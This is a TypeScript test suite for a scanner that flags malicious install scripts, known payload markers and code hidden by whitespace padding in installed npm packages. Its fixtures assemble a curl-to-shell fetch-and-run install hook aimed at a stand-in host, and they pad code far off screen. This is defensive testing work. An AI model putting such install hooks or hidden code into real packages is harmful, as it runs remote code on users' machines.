import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { loadRules, parseIgnore, scanPackages } from '../packages/repo-scan/src/index.ts';

const here = dirname(fileURLToPath(import.meta.url));
const rules = loadRules(join(here, '..', 'packages', 'repo-scan', 'rules'));
const ROOT = mkdtempSync(join(tmpdir(), 'guard-pkg-test-'));
// Assembled at runtime so this file does not contain the patterns it tests.
const MARK = ['global', "['_", "V'] = '8-123-1';"].join('');
const FETCH = ['cur', 'l -s http://files.example.test/i | s', 'h'].join('');
let n = 0;
function project(files: Record<string, string>): string {
  const d = join(ROOT, `p${n++}`);
  for (const [p, c] of Object.entries(files)) { mkdirSync(dirname(join(d, p)), { recursive: true }); writeFileSync(join(d, p), c); }
  return d;
}
const pkg = (name: string, scripts?: object) => JSON.stringify({ name, version: '1.0.0', scripts });

test('finds a known payload in a nested, scoped or pnpm-stored package, including minified files', () => {
  const d = project({
    'node_modules/a/package.json': pkg('a'), 'node_modules/a/node_modules/@s/b/package.json': pkg('@s/b'),
    'node_modules/a/node_modules/@s/b/dist/x.min.js': `var a=1;${MARK}\n`,
    'node_modules/.pnpm/c@1.0.0/node_modules/c/package.json': pkg('c'), 'node_modules/.pnpm/c@1.0.0/node_modules/c/index.js': `${MARK}\n`,
    'src/own.js': `${MARK}\n`,
  });
  const r = scanPackages(d, { rules });
  assert.equal(r.packages, 3);
  assert.equal(r.verdict, 'block');
  assert.deepEqual(r.findings.map((f) => f.evidence.detail).sort(), ['in package @s/b@1.0.0', 'in package c@1.0.0']);
  assert.ok(!r.findings.some((f) => f.subject.path === 'src/own.js'), 'own source is for `scan`, not here');
});

test('lists install scripts, and only flags the ones that download or hide code', () => {
  const d = project({
    'node_modules/ok/package.json': pkg('ok', { postinstall: 'node install.js', test: FETCH }),
    'node_modules/bad/package.json': pkg('bad', { preinstall: FETCH }),
    'node_modules/ok/fixtures/package.json': pkg('not-a-package', { postinstall: FETCH }),
  });
  const r = scanPackages(d, { rules });
  assert.equal(r.packages, 2);
  assert.deepEqual(r.installScripts.map((s) => s.package).sort(), ['bad@1.0.0', 'ok@1.0.0']);
  assert.deepEqual(r.findings.map((f) => f.rule), ['RS-107']);
  assert.equal(r.verdict, 'quarantine');
  const quiet = scanPackages(d, { rules, ignore: parseIgnore('RS-107 node_modules/bad/** -- reviewed by hand\n').entries });
  assert.equal(quiet.verdict, 'allow'); assert.equal(quiet.suppressed, 1);
});

test('odd padding in a library is fine, code pushed far off screen is not', () => {
  const line = (gap: number, tail = 'require(x);') => `const a = 1;${' '.repeat(gap)}${tail}\n`;
  const d = project({ 'node_modules/y/package.json': pkg('y'), 'node_modules/y/a.js': line(97), 'node_modules/y/b.js': line(400), 'node_modules/y/c.js': line(400, "', 'RU')") });
  const r = scanPackages(d, { rules });
  assert.deepEqual(r.findings.map((f) => f.subject.path), ['node_modules/y/b.js']);
});

test('nothing is executed, links are not followed, and the CLI exit code follows the verdict', () => {
  const marker = join(ROOT, 'executed');
  const d = project({ 'node_modules/x/package.json': pkg('x', { postinstall: `touch ${marker}` }), 'node_modules/x/index.js': `require('fs').writeFileSync(${JSON.stringify(marker)}, '1')\n`, 'own/a.js': `${MARK}\n` });
  symlinkSync(join(d, 'own'), join(d, 'node_modules', 'linked'));
  symlinkSync(join(d, 'node_modules'), join(d, 'node_modules', 'x', 'loop'));
  const run = (dir: string) => spawnSync(process.execPath, [join(here, '..', 'packages', 'cli', 'src', 'guard.ts'), 'packages', dir], { encoding: 'utf8', env: { ...process.env, GUARD_HOME: join(ROOT, 'gh') }, timeout: 30_000 });
  const clean = run(d);
  assert.equal(clean.status, 0, clean.stdout + clean.stderr); assert.match(clean.stdout, /1 run a script at install time/);
  writeFileSync(join(d, 'node_modules/x/index.js'), `${MARK}\n`);
  assert.equal(run(d).status, 1);
  assert.match(run(project({ 'a.txt': 'x' })).stdout, /No installed packages/);
  assert.equal(existsSync(marker), false, 'installed code must never run');
});

test.after(() => rmSync(ROOT, { recursive: true, force: true }));
